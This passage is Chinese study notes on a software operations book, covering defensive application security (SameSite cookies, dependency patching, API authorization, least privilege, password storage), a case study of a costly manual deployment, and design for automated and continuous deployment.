> 3. **用相对较新的 `SameSite` 属性收紧你的 cookie 策略：**
>    ```
>    Set-Cookie: SID=31d4d96e407aad42; SameSite=strict
>    ```
>    **`SameSite` 属性让浏览器只在文档的 origin 与目标的 origin 相同时才发送该 cookie。这包括子域 —— 所以 `account.example.com` 的 same-site cookie 不会被发到 `images.example.com`。**

> [!note] 两个实操约束（截至 2017 年 6 月）
> - **并非每个浏览器都支持 same-site cookie**：**Chrome 家族在桌面和移动端支持，Opera 也支持，但 Firefox、Internet Explorer 和 Edge 不支持。** 关注 Can I Use... 网站看你支持的浏览器何时具备该特性。
> - **Same-site cookie 不是零成本特性。特别是它可能需要你改变会话管理方案**：**当 cookie 声明为 "strict" 时，一个新页面上的顶级导航请求（从另一个系统进来的入站链接）就不是 same-site 请求。**
>
> **RFC 建议使用一对 cookie：**
> | Cookie | 属性 | 用途 |
> |---|---|---|
> | **session "read" cookie** | **非** same-site | 允许 HTTP GET 请求 |
> | **session "write" cookie** | **same-site strict** | **状态变更请求**所必需 |

**⑨ Using Components with Known Vulnerabilities（p229）**

> [!question] 有人在跑 Struts 2 的 2.3.0 到 2.3.32 之间，或 2.5.x 早于 2.5.10.1 的版本吗？
> **当心一个允许远程代码执行的攻击。（CVE-2017-5638）——那就是搞垮 Equifax 的东西。**
> **一旦你知道这个漏洞存在，事情应该只是升级到已修补版本并重新部署而已。但谁会去跟踪他们所有依赖的补丁级别呢？大多数开发者甚至不知道自己的依赖树里到底有什么。**

> [!warning] 一个反直觉的现实：大多数攻击是平庸的
> **悲哀的是，大多数成功的攻击并不是那种"零日漏洞、赶在他们得手前打补丁"的激动人心的类型**（那种类型造就了大预算惊悚片里令人难堪的场景）。**大多数攻击是平庸的（mundane）：一个工作台式的工具对 IP 地址探测数百个漏洞，其中有些是真正古老的。攻击者可能只是收集一份"目标与弱点"的清单，或者运行自动化的 exploit 把这台机器加进一个不断壮大的被攻陷"小兵"集合中。**

> [!tip] 三条可执行建议
> 1. **让你的应用保持最新。这意味着要搞定你的依赖树。用你的构建工具导出一份"进入你构建的所有制品"的报告。**
> 2. **别忘了构建工具本身的插件！它们也可能有漏洞。**
> 3. **把那份报告保存在某处，每周对照最新的 CVE 检查一次。更好的做法是：用一个构建工具插件，在你的任何依赖存在 CVE 时自动让构建失败**（OWASP Dependency Check）。**如果那工作量太大，你可以注册一个商业服务，比如 VersionEye。**
>
> **不过，许多漏洞从未被公开发布。有些在项目的邮件列表或 issue 跟踪器里被讨论，但没有拿到 CVE —— 所以你也应该盯着那些地方。**

**⑩ Underprotected APIs（p230）**

**Top 10 的最后一项也是这份清单上的新成员。REST 和富客户端的兴起把 API 提升为首要的架构关注点。对某些公司来说，API 就是它们的全部产品。确保 API 不被误用是至关重要的。**

> [!note] 为什么安全扫描器迟迟搞不定 API
> 一部分原因是**没有关于"一个 API 应该如何工作"的标准元数据描述**，这让测试工具很难从中提取任何信息 —— **毕竟，如果你说不清它应该如何工作，你怎么知道它什么时候坏了？**
> **更麻烦的是，API 本来就是给程序用的。而攻击工具也是程序。如果一个攻击工具出示了正确的凭据和访问令牌，它与一个合法用户无从区分。**

> [!tip] 防御的三个关键
> 1. **一种**舱壁**（bulkheading，见 Bulkheads, p98）**：**如果一个客户的凭据被盗，那很糟。如果攻击者能用那些凭据拿到其他客户的数据，那是灾难性的。API 必须确保恶意请求无法访问原始用户本来看不到的数据。**
>    **这听起来容易，做起来比你想象的棘手。例如：你的 API 绝对不能把超链接当作安全措施。** 换言之，**你的 API 可能生成一个指向某资源的链接，以此来表示"访问被授予"给那个资源。但没有任何东西规定客户端只会去点那个链接。它可能发出 10,000 次请求来摸清你的 URL 模板模式，然后为每一个可能的用户 ID 生成请求。**
>    > **结论：API 必须在"链接出去"时做授权，然后在"请求回来"时再次授权（authorize the link on the way out and then reauthorize the request that comes back in）。**
> 2. **你的 API 应使用可用的最安全通信手段。** 对面向公众的 API 这意味着 **TLS**。**务必将其配置为拒绝协议降级（protocol downgrades）。也要保持你的根证书颁发机构（CA）文件是最新的 —— 坏人攻陷证书的频率远高于你可能以为的。** 对**企业对企业（B2B）的 API**，你可能想使用**双向证书（bidirectional certificates）**，让每一端都验证对方。
> 3. **无论你用哪种数据解析器 —— JSON、YAML、XML、Transit、EDN、Avro、Protobufs 还是摩尔斯电码 —— 确保该解析器针对恶意输入做了加固。** **用一个生成式测试（generative testing）库喂给它成吨的伪造输入，确保它拒绝输入或以安全的方式失败。对 API 做模糊测试（fuzz-testing）尤其重要，因为按其本性，它们会以尽可能快的速度响应尽可能多的请求 —— 这让它们成为自动化破解者眼中的美味目标。**

#### 11.2 The Principle of Least Privilege（p231）

> [!abstract] 定义
> **"最小权限"原则要求：一个进程应拥有完成其任务所需的最低权限级别。这绝不包括以 root（UNIX/Linux）或 administrator（Windows）运行。应用服务需要做的任何事，都应该以非管理用户身份去做。**

> [!warning] 作者的亲身观察与三条理由
> - **我曾见过 Windows 服务器以 administrator 身份连续登录好几个星期 —— 还开着远程桌面 —— 只因为某个古老的供应商软件要求如此。**（**那个软件包还无法作为 Windows 服务运行，所以它本质上只是一个长时间开着机的 Windows 桌面应用。那不是生产就绪的！**）
> - **以 root 运行的软件自动成为目标。root 级软件的任何漏洞自动升级为关键问题。一旦攻击者攻破外壳拿到 root 权限，要确保服务器安全的唯一办法就是格式化并重装。**
> - **为了进一步隔离漏洞，每个主要应用都应该有自己的用户。例如，"Apache" 用户不该对 "Postgres" 用户有任何访问权限。**

> [!tip] 唯一可能的 root 例外：1024 以下的端口
> **在 1024 以下的端口上打开 socket 是 UNIX 应用可能需要 root 权限的唯一事情。** Web 服务器通常默认想开 80 端口。**但一个位于负载均衡器后面的 Web 服务器（见 Load Balancing, p177）可以使用任意端口。**

**Containers and Least Privilege（p231）**

> [!note] 容器带来的好处
> **容器提供了彼此之间不错的隔离度。与其在宿主操作系统上创建多个应用专用用户，你可以把每个应用打包进自己的容器。然后宿主内核会把容器化的应用彼此隔在各自的文件系统之外。这对降低容器的权限级别很有帮助。**

> [!warning] 但要小心：容器镜像很容易变成"半个操作系统"
> **人们常常从一个包含了大部分操作系统的容器镜像开始。有些容器化应用在容器里跑一整个 init 系统，允许多个 shell 和进程。到了那个点上，这个容器就有了自己相当大的攻击面。它必须被加固。**
>
> **悲哀的是，补丁管理工具目前还不知道如何处理容器。因此，一个容器化应用可能仍然带有 IT 几天或几周前就已经打过补丁的操作系统漏洞。**
>
> **解决方案是把容器镜像当作易腐商品（perishable goods）对待：你需要一个自动化构建流程，从上游基础镜像和你的本地应用代码创建新镜像。理想情况下这来自你的持续集成流水线。不过，务必为任何不再处于活跃开发中的应用配置定时构建（timed builds）。**

#### 11.3 Configured Passwords（p232）

> [!abstract] 一个绕不开的现实
> **口令是应用安全里的巴西坚果 —— 每一份混合坚果里都有它们，但没人想去处理它们。**
> **显然，不可能每次应用服务器启动都有人交互式地敲入口令。因此，数据库口令和向其他系统认证所需的凭据，必须配置在某个持久化文件里。**
>
> **一个口令一旦进了文本文件，它就是脆弱的。任何能访问含客户信息的数据库的口令，对攻击者都值数千美元，并可能给公司带来数千（甚至更多）的负面 publicity 或勒索成本。这些口令必须以获得得到的最高级别的安全来保护。**

> [!tip] 最低限度的四条要求
> 1. **生产数据库的口令应与其他任何配置文件分开保存。尤其要把它们排除在软件的安装目录之外。**
>    （**我曾见过运维把整个安装文件夹打包发回开发做分析 —— 例如在一次支持事故中。**）
> 2. **含口令的文件应只对拥有者可读，而拥有者应该是应用用户。**
> 3. **如果应用是用一种能执行权限分离（privilege separation）的语言写的，那么让应用在下调权限之前读取口令文件是合理的。那种情况下，口令文件可以由 root 拥有。**
> 4. **口令保险库（password vaulting）把口令保存在加密文件里，把安全问题从"保护多个文本文件"简化为"保护单个加密密钥"。** 这**有助于**保护口令，**但它本身不是一个完整的解决方案**。**因为很容易无意中改变或覆盖文件权限，应该使用诸如 Tripwire 这样的入侵检测软件来监控那些关键文件的权限。**

> [!note] KMS / Vault 在这里的用法
> **AWS KMS 在这里很有用：应用通过 API 调用获取解密密钥。这样加密后的数据（数据库口令）就不会与解密密钥待在同一个存储里！如果你用 Vault，那么它把数据库凭据直接保存在保险库里。**

> [!warning] 一个极易被忽视的泄露途径：内存转储
> **在每一种情况下，尽快把密钥从内存中清除都很重要。如果应用把密钥或口令留在内存里，那么内存转储也会包含它们。**
> - **UNIX 系统**：**core 文件就是应用的内存转储。一个能诱发 core dump 的攻击者就能拿到口令。最好在生产应用上禁用 core dump。**
> - **Windows 系统**：**"蓝屏死机"表示一次内核错误，伴随着一份内存转储。这个转储文件可以用 Microsoft 内核调试工具分析；取决于服务器的配置，它可能包含整台机器的物理内存的一份拷贝 —— 口令也在里面。**

#### 11.4 Security as an Ongoing Process（p233）

> [!abstract] 三句断言
> 1. **框架无法保护你免受 Top 10 的伤害。你公司 AppSec 团队的一次性评审也不能。**
> 2. **安全是一项持续的活动。它必须是你系统架构的一部分：关于加密通信、静态加密（encryption at rest）、认证和授权的关键决策，都是影响你整个系统的横切关注点（cross-cutting concerns）。**
> 3. **新的攻击一直在出现。你必须有一个流程来发现攻击（希望是在它们被用于对付你之前），并快速地修复你的系统。**
>
> **当你部署尚未经过实战加固（battle-hardened）的技术时，这一点尤其正确。带有新 API 的新技术会有漏洞。这并不意味着你应该放弃它提供的优势 —— 它的意思是你需要对它保持警惕、及时打补丁。确保你能在接到通知的瞬间重新部署你的服务器。**

#### 11.5 Wrapping Up（p233）

> [!note] 全章收尾（也是 Part II 的收尾）
> **应用安全影响生命与生计。这是另一个我们需要同时考虑组件级行为和系统整体行为的领域。两个安全的组件，组合起来并不必然构成一个安全的系统。**

---

## Part III — Deliver Your System（p236）

> [!abstract] 第三部分主线
> 我们完成了从物理基底（铜、硅、氧化铁）一路向上到系统性考量的缓慢拉镜头。**在下一部分，我们将看向"真相时刻"：部署（deployment）！**

> [!note] 第 11 章结尾的补充（属于 Part II 收尾）
> **当心"派壳"式防御。内部 API 需要用良好的认证和授权来保护。在线上加密数据也至关重要，即使是在一个组织内部。**
> **今天不存在所谓的"安全边界"。惨痛的经验表明：入侵可以在被发现之前存在很长时间 —— 足够攻击者设计出食谱去够到那些甜美的用户数据。**
>
> **对应用安全的完整论述远远超出本书范围。本章涵盖的主题之所以占有一席之地，是因为它们位于软件架构、运维和安全的交集处。把这当作一段旅程的起点 —— 从这里沿着线索走进 CVE、CWE 和 CERT 那个丰富而可怕的世界。**

### 第 12 章 Case Study: Waiting for Godot（p237）

> [!abstract] 案例的定位
> **只写代码是不够的。在它跑在生产之前，什么都不算完成。**
> **有时候通往生产的路是一条平坦开阔的高速公路。另一些时候 —— 尤其是在老系统上 —— 它是一条泥泞的小道，点缀着坑洼、强盗，以及带边防检查站的关卡。这就是糟糕的那一种。**

> [!note] 关于本章结构
> 本章是**叙事体案例**，原书**没有编号小节**。为了便于复习，下面按叙事节拍切分（`####` 标题为复习方便而设，非原书编号）。

#### 12.1 凌晨 1:17 的会议室（p237）

- **墙上钟的分针指向凌晨 1:17。** 作者发誓时间已经停了，**一直都是 1:17**。他看过足够多的黑色电影，以至于期待有一只苍蝇爬过钟面。**没有苍蝇。连苍蝇都睡着了。**
- **Polycom 里有人在报状态。那是一位 DBA。其中一条 SQL 脚本没跑对，但他"修好"了它 —— 办法是换一个用户 ID 去跑。**
- **墙上的钟现在没什么意义了。我们的 Lamport 时钟还卡在午夜前一点点。playbook 里有一行写着"SQL 脚本 23:50 完成"。我们还在跑 SQL 脚本，所以按逻辑我们还在 23:50。**
- **在天亮之前，我们需要 playbook 时间和太阳时（solar time）收敛，这次部署才能成功。**

> [!tip] Lamport 时钟（复习要点）
> 这是一处极妙的类比：**在分布式系统里，"当前时间"不是墙上时钟，而是"系统事件推进到的位置"。** 部署 playbook 就是一个**逻辑时钟**：**只要第 N 行还没完成，系统在逻辑上就还停在那个时刻。** 部署的目标就是**让逻辑时钟追上真实时钟**。

#### 12.2 从昨天下午开始的 playbook（p237–238）

| 时间点 | 事件 |
|---|---|
| **前天** | **开始评审和更新 playbook。我们有一个"更新流程的流程"（a process for updating the process）。release commander 逐行走一遍，我们逐行确认或针对本次发布做更新。每次评审会议要 2–3 小时。** |
| **昨天下午** | playbook 的第一行开始：来自**每个领域**的一轮状态汇报 —— dev、QA、content、merchants、order management 等等 |
| **下午 3:00** | **go/no-go 会议**。每个人都投了 go，**尽管 QA 说他们还没测完，可能仍会找到一个 showstopper** |
| **会后** | **一封邮件发给业务相关方（business stakeholders），宣布部署将推进。这封邮件是他们回家、下午四点吃晚饭、睡一会儿的信号。我们需要他们凌晨 1 点起床来"冒烟测试"新功能。那就是我们的 UAT 窗口：凌晨 1 点到 3 点。** |
| **凌晨 1:17** | **业务相关方醒着等着干活。我等着干我的活。** |

> [!info] 部署军队的规模
> **围着长条会议桌，二十多个脑袋埋在笔记本上 —— 看起来像是在向 Polycom 祈祷："请说它成功了。请说它成功了。"**
> **同样多的人从全球四个地点拨进同一个电话会议桥。**
> **总计：这次发布将在 24 小时内消耗我们四十多个人。**
> **运维团队的大部分成员在场。其余的在睡觉，这样他们早上能精神饱满地处理遗留问题。**（**不久前我们出过一次被归咎于疲劳的操作失误。所以现在 playbook 里有一行是让"B 队"回家睡觉。**）
>
> 作者曾试图偷偷塞进 Sandra Boynton 的 *Going to Bed Book* 里的句子：
> > **"The day is done, they say goodnight. / And somebody turns off the light."**
>
> **但 playbook 没有留给奇思妙想的空间。**

#### 12.3 我是 Sys Ops（p238）

**Lamport 时钟趁作者没看的时候跳了一下。release commander 告诉 Sys Ops 去更新符号链接 —— 那是他的提示：他就是 Sys Ops。**

> [!note] 一段时代感极强的技术细节
> **"DevOps" 这个词还要再过一年才存在，而且存在于与这间会议室不同的另一个星系。**
> 作者**在他登录到 jumphost 的 PuTTY 窗口里敲下 Enter —— jumphost 是其他人唯一接受 SSH 连接的机器。**
>
> **他的脚本在每台机器上做三件事：**
> 1. **更新一个符号链接，指向新的代码投放（code drop）；**
> 2. **运行 JSP 预编译器；**
> 3. **启动服务器进程。**
>
> **另一个脚本在几小时前已经把代码放到了服务器上。**

**然后就是等待 UAT 结束。**

> [!warning] "最没用的一条 bug 报告"
> **Polycom 里传出一个声音说"它没生效（It didn't work）"，现场气氛为之一振。这可能是有史以来收到的最没有帮助的 bug 报告。**
> **结果发现，那个人在测的是一个不属于本次发布的页面，而且那个页面有一个两三年前的已知 bug。**

#### 12.4 餐巾纸上的算术：这次部署多少钱？（p238）

> [!info] 一次真实的成本估算
> **作者不太能忍受无聊，在思考完荧光灯嗡嗡声的本质（以及在 50 赫兹供电的国家那个音高必定不同）之后，开始琢磨这次部署要花多少钱。**
>
> **一点餐巾纸算术让他惊讶到做了张电子表格：军队规模 × 一天。他不知道成本结构，但可以猜每人每小时 100 美元不会差太远。再加上站点"钓鱼去了（gone fishing）"期间的一些销售损失 —— 但不会太多，因为我们是在一天中交易清淡的时段离线。**
>
> | 项目 | 数值 |
> |---|---|
> | 人力 | **40+ 人 × 24 小时** |
> | 单价 | **≈ $100 / 小时 / 人** |
> | 加上 | 离线期间的销售损失（不多，因为在低谷时段） |
> | **单次部署成本** | **≈ $100,000** |
> | **频率** | **每年 4–6 次** |

> [!abstract] 对照：Etsy 的 "deployinator"
> **多年后，作者在线上零售商 Etsy 亲眼目睹了一次部署。一位投资人正在访问，作为访问流程的常规一环，公司让他按下按钮来运行他们的 "deployinator"。**
> **那位投资人看起来是满意，但并不觉得了不起。作者感到一种冒泡的歇斯底里 —— 他想揪住他的衣领：你不明白这意味着什么吗？这有多么不可思议吗？**
>
> **与此同时，他有一种深切的失落感：所有那些在部署军队里的时间。所有那些被浪费的潜能。被浪费的人性！把人当成 bot 一样使用。打乱生活、家庭、睡眠节奏……这一切都是如此浪费。**

#### 12.5 UAT 失败与回滚（p239）

> [!warning] 失败的真正原因：QA 环境与生产数据不匹配
> **最终，我们的部署没有通过 UAT。某个功能之所以在 QA 通过了，是因为 QA 环境里的数据与生产不匹配。**（**"要是我以前听过这个就打断我。"**）
>
> **生产里有额外的内容，其中包含一些 JavaScript，用来从一个第三方重写页面的一部分，而它与新的页面结构配合不起来。**
>
> **墙上的钟显示大约凌晨 5 点，我们完成了回滚流程。那天下午，我们开始计划在两天后进行的第二次尝试。**

> [!note] 承上启下
> **你可能也有自己的一支部署军队。你的生产软件存在得越久，这种可能性就越大。**
> **在接下来的章节里，我们会看导致这种反模式的力量，也会看如何爬出绝望之坑。**
> **你将看到，让部署变得更快、更例行公事，会有立竿见影的财务收益。但不止如此 —— 一个良性循环会启动，给你新的超能力。而最好的一点是：你可以停止把人类的潜能浪费在本该是脚本的工作上。**

### 第 13 章 Design for Deployment（p241）

> [!abstract] 本章承诺
> 上一章我们困在一场活生生的噩梦里 —— 那些无休止的、浪费无数小时和美元的部署之一。**现在我们把目光转向更甜美的梦：自动化部署，甚至持续部署。**
> **本章你将学到如何设计你的应用以便于轻松上线（easy rollout）。一路上我们会看到：打包（packaging）、集成点版本化（integration point versioning）和数据库 schema。**

#### 13.1 So Many Machines（p241）

> [!warning] 术语澄清（本章专用约定）
> 考虑到我们现在拥有的虚拟化和部署选项的多样性，**server、service、host 这些词已经变得含混**。在**本章余下部分**：
>
> | 术语 | 本章含义 |
> |---|---|
> | **machine** | **一个"可配置的操作系统实例"的简单替身**。跑在真机上的话它指物理主机；跑虚拟机、容器或 unikernel 的话，那就是那个单元。**当区分重要时，正文会明确指出。** |
> | **service** | **供他人使用的可调用接口。一个 service 总是由运行在多台机器上的、冗余的软件副本构成。** |
>
> **那么我们现在在哪儿？我们拥有比以往更多在生产中运行软件的方式。净结果是：我们的环境里有比以往更多的机器，而且大部分是虚拟的。**
>
> **我们谈论"宠物（pets）与牲畜（cattle）"，但考虑到它们短暂的生命跨度，我们应该把其中一些叫做"蜉蝣（mayflies）"。** 有些机器运维人员从未碰过，因为它们是由其他机器创建的。**这意味着又有更多配置需要管理，也需要更多配置管理工具来帮助我们。**
>
> **如果我们接受这种复杂性，我们当然应该从中拿回一些东西 —— 其形式就是部署期间更高的正常运行时间（uptime）。**

#### 13.2 The Fallacy of Planned Downtime（p242）

> [!abstract] 全书的基本前提之一
> **贯穿本书，我们的根本前提是：1.0 版是系统生命的开始。这意味着我们不该为"一次或几次"生产部署做计划，而是为"一次又一次"做计划。**
>
> **很久以前，我们写好软件、打个 zip 包、把它扔过墙给运维，让他们去部署。如果他们人好，也许我们还会附上一份发布说明，讲讲他们该设置哪些新的配置选项。运维会安排一些"计划内停机（planned downtime）"来执行这次发布。**

> [!warning] 我讨厌"计划内停机"这个说法
> **从来没有人把这个计划透露给用户。对用户来说，停机就是停机。你发的那封宣布停机的内部邮件，对用户而言一点都不重要。**
>
> **发布应该像《黑衣人》里 Agent K 说的那样：**
> > **"总有 Arquillian 战舰、Corillian 死亡射线、或者星际瘟疫（或者一次要部署的大版本），而用户能继续过他们快乐生活的唯一方式，就是他们对此毫不知情！"**

> [!question] 核心矛盾：系统视角 vs 用户视角
> **大多数时候，我们是为"发布之后"的系统状态做设计的。麻烦在于，那假设了整个系统可以在某个瞬时的量子跃迁中被改变。但事情不是那样运作的 —— 更新系统的过程需要时间。**
>
> **一个典型的设计要求系统总是把自己看成处于"之前"或"之后"状态，永远不是"期间"。但用户会看到"期间"状态的系统。即便如此，我们希望避免打断他们的体验。我们如何调和这两种视角？**
>
> **我们可以通过"让应用把部署这个动作、以及发布进行中的那段时间考虑在内"来做到。换言之：我们不只是为最终状态编写代码，然后把"如何让这些东西在生产跑起来"留给运维去想办法。我们把部署当作一个特性（treat deployment as a feature）。**

**本章余下部分处理三个关键关注点：自动化（automation）、编排（orchestration）、零停机部署（zero-downtime deployment）。**

#### 13.3 Automated Deployments（p242）

> [!note] 本节的目的
> 本节描述**部署工具本身**，为的是给我们一个基线，以理解它们所施加的设计作用力。这个概述**不足以让你拿起 Chef 就开始写部署 recipe**，但**它会把 Chef 和类似的工具放进上下文**，让我们知道该拿手里的食材怎么办。

**13.3.1 The Build Pipeline（p243）**

**第一个值得关注的工具是构建流水线（build pipeline）。它在有人向版本控制提交一次变更后接手**（有些团队喜欢对 master 的每一次提交都构建；另一些要求某个特定 tag 才触发构建）。

> [!tip] 构建流水线 vs 持续集成
> **在某种意义上，构建流水线是一个长得过大的持续集成（CI）服务器**（事实上，构建流水线经常就是用 CI 服务器实现的）。
> **流水线同时横跨开发和运维活动。它开始时和 CI 一模一样 —— 覆盖单元测试、静态代码分析、编译这类开发关注点的步骤。**
> **CI 在发布一份测试报告和一份归档后就停了；而构建流水线会继续跑一系列步骤，最终以一次生产部署告终。这包括把代码部署到试验环境（真实的或虚拟的，可能是一个全新的虚拟环境）、运行迁移脚本、以及执行集成测试。**

> [!info] 建议复习原书图表：第 243 页 - 构建流水线
> **Developer →(commit)→ Version Control →(notify)→ Build Manager → Analyze / Compile / Unit Test / Package → Artifacts → Deploy Trial → In Situ Test → Deploy Real → Publish；Config Mgmt 在 Deploy 阶段被使用，Build Logs 被 post。**
> 核心结论：**构建流水线的每一级都在寻找"拒绝这次构建"的理由 —— 更像一个"构建漏斗（build funnel）"。**

> [!warning] 是"流水线"，其实是"漏斗"
> **我们叫它构建流水线，但它更像一个构建漏斗。构建流水线的每一阶段都在寻找拒绝这次构建的理由。**
> - **测试失败了？拒绝它。**
> - **Lint 抱怨了？拒绝它。**
> - **构建在 staging 里没通过集成测试？拒绝它。**
> - **完成的归档"闻起来不对劲"？拒绝它。**
>
> **实际流水线里你大概会有更多、更小的步骤。例如 "deploy trial" 通常会包含本章后面会看到的准备、上线和清理阶段。**

> [!info] 工具举例（作者提醒：别掉进分析陷阱）
> **Jenkins** 大概是当下最常用的；作者个人也喜欢 **Thoughtworks 的 GoCD**。一批新工具在争夺这个领域，包括 **Netflix 的 Spinnaker** 和 **Amazon 的 AWS Code Pipeline**。你总还有用 shell 脚本和 post-commit hook 自己造一个的选项。
>
> > **我的建议是躲开"分析陷阱"（analysis trap）。别试图找到最好的工具，而是挑一个够用的，然后把它用熟。**

**13.3.2 Configuration Management：手动 vs 自动角色分配（p244）**

在构建流水线的尾端，我们看到构建服务器与配置管理工具交互。大量开源和商业工具瞄准部署，**它们都共享一些属性**：

> [!tip] 声明式（declarative）而非命令式
> **首先，你用工具能理解的某种描述来声明你期望的配置。这些描述存在于文本文件里，因此可以被版本控制。**
> **它们不像 shell 脚本那样描述"要采取的具体动作"，而是描述机器或服务的期望终态（desired end state）。工具的工作是搞清楚需要哪些动作才能让机器匹配那个终态。**

| 角色分配方式 | 机制 | 适用 |
|---|---|---|
| **手动分配（manual assignment）** | **运维人员告诉工具每台主机或虚拟机必须做什么**，工具随后在该主机上铺开那个角色的配置 | 长期存在的机器 |
| **自动角色分配（automatic role assignment）** | **运维人员不替具体机器挑角色**，而是提供一份配置说：**"服务 X 应该在这些位置上运行 Y 个副本。"** | **与 PaaS 基础设施天然配套** |

> [!info] 建议复习原书图表：第 244 页 - 手动角色分配
> Admin 对 Server 1/2/3 分别 apply "web" / "app" / "web"。
> 核心结论：**人决定"哪台机器跑什么"。**

> [!info] 建议复习原书图表：第 245 页 - 自动角色分配（PaaS Controller）
> Admin 说 "I need 2 'web', 1 'app'" → PaaS Controller 在 Host 1/2/3 上自行决定哪个 VM 跑什么。
> 核心结论：**平台把"请求的容量"与"约束条件"结合：它找有足够 CPU、RAM 和磁盘的主机，但避免把实例并置（co-locating）在同一主机上。由于服务可能跑在任意数量、具有不同 IP 地址的不同机器上，平台还必须为负载均衡和流量路由配置网络。**

**13.3.3 Convergence vs Immutable Infrastructure（p245）**

| 打包与交付策略 | 机制 | 隐喻 |
|---|---|---|
| **Convergence（收敛）** | **启动一个最小镜像后做全部安装**：一组可复用、可参数化的脚本安装 OS 包、创建用户、建目录、从模板写文件，并安装指定的应用构建。**这种情况下，"脚本"是一个交付物，"打包好的应用"也是一个交付物。**<br>**"收敛"方法要求部署工具检查机器当前状态，并制定一个计划去匹配你声明的期望状态。那个计划几乎可以涉及任何事：复制文件、把值代入模板、创建用户、微调网络设置等等。每个工具也都有指定各步骤间依赖的方式 —— 目录必须在复制文件之前存在；用户账户必须在文件能归属于它们之前创建，诸如此类。** | **宠物（pets）** |
| **Immutable Infrastructure（不可变基础设施）** | **打包单元是一个虚拟机或容器镜像**，由构建流水线完整构建并注册到平台上。**如果镜像需要任何额外配置，必须由环境在启动时注入。** 例如 **Amazon Machine Images（AMIs）被打包为虚拟机；从 AMI 创建的机器实例可以查询自己的环境，以找出在启动时提供的 "user data"。** | **牲畜（cattle）** |

> [!warning] 不可变阵营的论证：收敛永远不奏效
> **假设一台机器已经存在一段时间了，是许多次部署的幸存者。某些资源可能处于一种配置管理工具根本不知道如何修复的状态 —— 没有办法从当前状态到达期望状态。**
>
> **另一个更微妙的问题是：机器状态的一部分甚至根本没有被包含在你的配置 recipe 里。这些会被工具原封不动地留下，但可能与你预期的截然不同 —— 想想内核参数和 TCP 超时这类东西。**
>
> **在不可变基础设施下，你总是从一个基础 OS 镜像开始。与其试图从一个未知状态收敛到期望状态，你总是从一个已知状态（主 OS 镜像）开始。这应该每次都成功。即便不成功，至少测试和调试 recipe 是直截了当的 —— 因为你只需要考虑一个初始状态，而不是一台长寿机器那"层层抹灰"般的外观。需要变更时，你更新自动化脚本并构建一台新机器。然后那台过时的机器可以直接被删除。**

> [!note] 对应关系的总结
> **不出所料，不可变基础设施与 IaaS、PaaS 和自动映射紧密结盟。收敛则更常见于物理部署、以及长寿的虚拟机和手动映射。**
> **换句话说：不可变基础设施是给"牲畜"的，收敛是给"宠物"的。**

#### 13.4 Continuous Deployment（p246）

> [!abstract] 未部署的代码 = 纯负债
> **从开发者把代码提交到仓库、到它跑在生产之间的这段时间里，代码是纯粹的负债（pure liability）。**
> **未部署的代码是未完成的库存（unfinished inventory）。它有未知的 bug。它可能破坏伸缩性或造成生产停机。它可能是一个没人想要的功能的绝佳实现。在你把它推到生产之前，你无法确定。**
> **持续部署的思想就是把这段延迟尽可能缩短，以最小化未部署代码的负债。**

> [!warning] 一个恶性循环
> **部署规模与风险之间也存在一个恶性循环：**
>
> | 环节 | 效应 |
> |---|---|
> | **从 check-in 到生产的时间变长** | → **每次部署里累积更多变更** |
> | **更大的部署、更多的变更** | → **风险更高**（bug 与停机的风险） |
> | **风险兑现了** | → **最自然的反应是增加评审步骤，作为缓解未来风险的手段** |
> | **增加评审步骤** | → **拉长了 commit→production 的延迟，进一步增加风险** |
>
> **只有一种方法能打破这个循环：把"如果它痛，就更频繁地做它（If it hurts, do it more often）"这句箴言内化。**
> **在极限情况下，那句话意味着"持续地做每件事"。对部署来说，它意味着：在每一次提交上都跑完整的构建流水线。**

> [!info] 建议复习原书图表：第 247 页 - 部署恶性循环
> **Longer delay between deployments → More changes in each deployment → Higher risk of bugs and downtime → Review processes →（回到）Longer delay**
> 核心结论：**评审流程本身是循环的燃料；唯一的出口是提高频率、缩小批量。**

> [!question] 最后一个阶段：自动上线还是人工确认？
> **我们看到差异的地方是构建流水线的最末端。有些团队自动触发最终的生产部署；另一些有一个"暂停（pause）"阶段，必须由某个人给出正面确认："是的，这个构建是好的。"**（换个说法，那句话是：**"是的，如果这次失败了你可以炒了我。"**）
>
> **两种方式都有效，选哪个极大程度上取决于你组织的语境：**
> - **如果"走得慢"的成本超过"部署出错"的成本 → 你会倾向于自动部署到生产。**
> - **在一个安全关键或高度受监管的环境里，一次错误的成本可能远大于相对于竞争对手走得慢的成本 → 你会倾向于在推向生产前加一道人工检查。**
>
> **你只需要确保：每当需要发生一次变更时，都有一个被授权的"按钮按下者（button-pusher）"可用 —— 哪怕那是凌晨两点的一次紧急代码变更。**

#### 13.5 Phases of Deployment（p248）

> [!note] 光谱的两端
> **持续部署最早出现在用 PHP 的公司里，这并不奇怪 —— 一个 PHP 应用的部署可以简单到把一些文件复制到生产主机上。到那台主机的下一个请求就会拿到新文件。唯一要担心的是：在文件只被复制了一部分时进来的那个请求。**
>
> **在光谱的另一端，想想一个五百万行的 Java 应用，被构建成一个大 EAR 文件；或者一个有几百个 assembly 的 C# 应用。这些应用要花很长时间复制到目标机器上，然后再花很长时间重启一个大型运行时进程。它们通常还有内存缓存和数据库连接池要初始化。**

**13.5.1 粒度光谱（p248）**

> [!info] 建议复习原书图表：第 248 页 - 打包粒度光谱
> **Files（Static Sites、PHP、CGI Scripts）→ Archives（.rpm / .deb / .msi / .ear / .war / .exe / .jar / .dll / gem）→ Whole Machines（AMI、Container、VMDK）**
> 核心结论：**越往右，打包程度越高；单文件、无运行时进程永远比"复制归档文件 + 重启应用容器"快，而后者又永远比"复制 GB 级虚拟机镜像 + 启动操作系统"快。**

> [!warning] 粒度决定时间，时间决定滚动计划
> **我们可以把这个粒度大小与"更新单台机器所需的时间"联系起来。粒度越大，应用和激活它所需的时间就越长。**
> **当我们把一个部署铺开到很多机器上时必须把这一点考虑进去 —— 计划一个 30 分钟的滚动部署窗口，却发现每台机器需要 60 分钟来重启，是毫无意义的！**

**13.5.2 微观与宏观两个时间尺度（p248）**

**当我们铺开一个新版本时，宏观和微观两个时间尺度都在起作用：**
- **微观时间尺度**适用于单个实例（主机、虚拟机或容器）；
- **宏观尺度**适用于整个上线过程。
- **这种嵌套给了我们如下结构：一个大尺度进程，里面嵌套着许多个体进程。**

> [!info] 建议复习原书图表：第 249 页 - Deployment 的嵌套结构
> **Deployment ⊃ { Prep, Rollout（⊃ 每个 Instance Update：Prep → Drain → Update → Startup）, Cleanup }**，新旧版本在 Rollout 期间共存。
> 核心结论：**部署不是一个瞬间切换，而是一段"新旧版本同时存在"的时间跨度。**

**微观层面必须理解的四段时间（p249）：**

| # | 时间段 | 说明 |
|---|---|---|
